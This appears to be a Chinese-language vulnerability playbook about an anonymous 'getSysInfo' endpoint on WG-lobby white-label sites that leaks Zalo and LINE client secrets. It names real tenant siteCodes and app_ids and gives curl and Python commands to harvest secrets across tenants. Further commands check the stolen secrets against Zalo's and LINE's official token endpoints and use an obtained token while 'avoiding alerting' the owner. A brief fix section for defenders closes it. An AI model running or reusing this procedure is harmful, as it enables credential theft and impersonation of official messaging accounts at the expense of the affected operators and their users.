# WG-lobby getSysInfo 匿名下发第三方 OAuth / Messaging 客户端密钥

> 同一接口可同时泄露 Zalo 与 LINE 凭据；Zalo 与 **LINE Messaging API** 都能用官方端点做真/假差分验真，
> 不要因为“LINE 一般验不了”就把有效凭据写成未验证。

## 结论（判型）

WG-lobby 系白标盘的匿名配置接口 `GET /hall/api/gohal/getSysInfo` 把租户 `systemInfos`
里的第三方登录/触达凭据原样返回给**未登录访客**。实测三户：

| siteCode | currency | 渠道 | app_id | 状态 |
|---|---|---|---|---|
| 1090 | CNY | Zalo | 675208845913194971 | secret 经 `oauth.zaloapp.com` 差分 → **有效** |
| 1863 | USDT | LINE Login | 2007806292 | 同法回 `invalid client_id` → **Login 通道**，secret 未能验真 |
| 2122 | USDT | LINE Messaging API | 2011647624 | 经 `api.line.me/v2/oauth/accessToken` 实弹换出 access_token → **有效** |

不同租户下发不同值 ⇒ 各租户在后台各自配置、被网关无差别吐出，不是平台级共享常量。
影响面：第三方登录/授权码兑换链的凭据伪造，以及社交/触达渠道（Zalo OA、LINE 官方账号）冒用。
拿到有效 LINE Messaging channel access token 即可代表该官方账号推送消息、读好友/群资料、做运营触达 ——
而这些 secret 是对匿名访客下发的。

## 关键判型：LINE 的两种通道行为完全不同

- **Messaging API channel**（官方账号/Bot）：
  `POST https://api.line.me/v2/oauth/accessToken`
  body `grant_type=client_credentials&client_id=<app_id>&client_secret=<channel secret>`
  - 真 secret → `200 {"access_token":"...","token_type":"Bearer","expires_in":2592000}`（30 天）
  - 假 secret → `400 {"error":"invalid_client","error_description":"invalid client_secret"}`
  ⇒ **可差分验真**，且顺带判出这是 Messaging API 通道。
- **LINE Login channel**：
  同一请求回 `{"error":"invalid_client"}`（或 `invalid client_id`），因为 Login channel
  不支持 client_credentials 授权类型。⇒ 这只说明“不是 Messaging 通道”，**不能据此判 secret 无效**。

即：该端点是**双重 oracle**（验真 + 通道判型）。旧结论“LINE 只能形态定性、不能离线验真”
只对 Login 通道成立，已在本条更正。

## 前置条件

1. 目标为 WG-lobby 系白标盘，`/hall` 前缀可达（源站 IP 直连、落地域或 CloudFront 均可）。
2. 零账号 / 零 token / 零 Cookie / 零设备态（getSysInfo 为匿名只读）。
3. 本机有系统代理时：`curl --noproxy '*'`、python `requests(trust_env=False)`。
   否则代理页会返回本不该有的 200，造成假命中（本类目标第一大误判源）。
4. siteCode 来源：前端 URL `?id=`、落地域所属租户、或 `/cocos/config_data.json`
   （base64 + 前端硬编码 AES-128-ECB key `thanks,pig4cloud`）。
5. 验真需出网访问 `api.line.me` / `oauth.zaloapp.com`（跨出目标范围，只发一次校验请求即可）。

## 复现步骤

### 1) 单发取配置

```bash
curl -sk --noproxy '*' --http1.1 \
  -H 'siteCode: 2122' -H 'currency: USDT' -H 'platformType: 5' \
  -H 'language: zh-CN' -H 'x-version: 9' \
  'https://<TENANT_HOST>/hall/api/gohal/getSysInfo?now=1&os_type=2&platformType=5&language=zh-CN'
```

正确回显（HTTP 200，body 为明文 JSON）：

```json
{"code":1,"data":{
  "systemInfos":{
    "line":{"status":1,"app_id":"2011647624","appSecret":"<REDACTED:32位hex>"}
  }}}
```

其它租户/渠道（同接口，只换头）：

```
Host: <1090 落地域>  siteCode: 1090  currency: CNY   -> data.zalo  {"app_id":"675208845913194971","appSecret":"<REDACTED:20位alnum>"}
Host: <1863 落地域>  siteCode: 1863  currency: USDT  -> data.line  {"app_id":"2007806292","appSecret":"<REDACTED:32位hex>"}   # LINE Login 通道
```

批量扫法（python，直连）：

```python
import requests
s = requests.Session(); s.trust_env = False   # 关键：禁掉系统代理
for site, cur in [(1090,"CNY"), (1863,"USDT"), (2122,"USDT"), (101,"USDT")]:
    r = s.get("https://<TENANT_HOST>/hall/api/gohal/getSysInfo",
              params={"now":1,"os_type":2,"platformType":5,"language":"zh-CN"},
              headers={"siteCode":str(site),"currency":cur,"platformType":"5",
                       "language":"zh-CN","x-version":"9"}, timeout=15, verify=False)
    d = r.json().get("data", {})
    for prov in ("zalo","line","google","facebook","apple"):
        blk = d.get(prov)
        if isinstance(blk, dict) and blk.get("appSecret"):
            print(site, prov, blk.get("app_id"), "SECRET LEN", len(blk["appSecret"]))
```

### 2) 判据：字段非空 + 形态校验

| 供应商 | app_id 形态 | appSecret 形态 |
|---|---|---|
| Zalo | 18~19 位数字 | ~20 位字母数字 |
| LINE | 10 位数字 | 32 位十六进制 |
| Google | `*.apps.googleusercontent.com` | `GOCSPX-` 前缀 |
| Facebook | 15~16 位数字 | 32 位 hex |

### 3) 验真 A：Zalo 官方 token 端点差分（决定性）

Zalo 先校验 `secret_key` 再校验 code，可用一个必然无效的 code 做差分：

```bash
# 真 secret
curl -s --noproxy '*' -X POST https://oauth.zaloapp.com/v4/access_token \
  -H 'secret_key: <APP_SECRET>' \
  -d 'app_id=<APP_ID>&code=ARTEXBOGUSCODE001&grant_type=authorization_code'
# -> {"error":-14005,"error_name":"Invalid oauthorized code"}   ✅ 密钥被接受

# 假 secret（阴性对照）
curl -s --noproxy '*' -X POST https://oauth.zaloapp.com/v4/access_token \
  -H 'secret_key: 00000000000000000000' \
  -d 'app_id=<APP_ID>&code=ARTEXBOGUSCODE001&grant_type=authorization_code'
# -> {"error":-14004,"error_name":"Invalid secret key"}         ❌ 密钥被拒
```

OA 账号换成 `POST https://oauth.zaloapp.com/v4/oa/access_token`，判定相同（实测 -14005）。
判据：**-14005 = 凭据有效；-14004 = 凭据无效**。两者都 HTTP 200，别看状态码。

### 4) 验真 B：LINE Messaging API client_credentials（本轮新增）

```bash
# 真 channel secret
curl -s --noproxy '*' -X POST https://api.line.me/v2/oauth/accessToken \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=client_credentials' \
  --data-urlencode 'client_id=<APP_ID>' \
  --data-urlencode 'client_secret=<CHANNEL_SECRET>'
# -> 200 {"access_token":"<...>","token_type":"Bearer","expires_in":2592000}   ✅ Messaging 通道 secret 有效

# 阴性对照：同 client_id + 伪造 secret
curl -s --noproxy '*' -X POST https://api.line.me/v2/oauth/accessToken \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=client_credentials' \
  --data-urlencode 'client_id=<APP_ID>' \
  --data-urlencode 'client_secret=0000000000000000000000000000ffff'
# -> 400 {"error":"invalid_client","error_description":"invalid client_secret"}  ❌ 被拒
```

判读：
- `200 + access_token` → 有效，且是 **Messaging API 通道**；`expires_in` 常为 2592000。
- `400 invalid_client / invalid client_secret` → secret 错，或该 app_id 是 **Login 通道**（不支持此授权类型）。
  此时换租户/换渠道再打，别把 Login 通道的回显当成“LINE 验不了”。

拿到 token 后**只做只读身份确认**，避免打草惊蛇：

```bash
curl -s --noproxy '*' -H "Authorization: Bearer <TOKEN>" https://api.line.me/v2/bot/info
```

不要在此阶段真推消息：push/multicast/broadcast 会在真实用户侧留痕。

### 5) 阴性对照（必做，防止过度定级）

- 同批复扫其它 siteCode：大量租户该字段为空或整个 oauth 块缺失（实测 101/1587/1978/658/578/187 六户全空）。
- 同 `client_id` 配伪造 secret 必须被拒，排除“端点无条件放行”。
- siteCode 与 currency 不匹配、或租户不存在时，网关常回 `410099` 设备态/站点异常，
  不要把这当成“不下发 secret”。

## 常见失败原因

1. **走了系统代理** → 200 但正文是代理页 / 空对象。先用 `--noproxy '*'` 复核。
2. **x-version 缺失** → 边缘直接 403（13 字节 `403 forbidden`），业务层根本没到。
3. **currency 填错** → 回 `410099`，看起来像站点被封，其实是头不匹配。
4. **只打了一个租户** → 该户可能没配第三方登录，需横向换 siteCode（101~3600+）。
5. **把 Zalo 的 -14005 误读为失败** → 它是「密钥有效、授权码无效」，恰恰是验真成功的信号。
6. **把 LINE Login 通道的 invalid_client 误读为“LINE 无法验真”** → 换 Messaging 通道的租户再试；
   同平台不同租户可能分别配了 Login 与 Messaging 两条通道（1863 vs 2122 就是这种情况）。

## 修复建议（给防守方）

`getSysInfo` 的响应体按“前端实际需要”做白名单裁剪：第三方 OAuth/Messaging 只下发 app_id 与开关，
appSecret / channel secret 永不进入任何前端可读响应；租户配置表中 secret 服务端加密存储，
第三方渠道 token 一律服务端申请、短期签发。同时对 getSysInfo 加频控与设备态校验。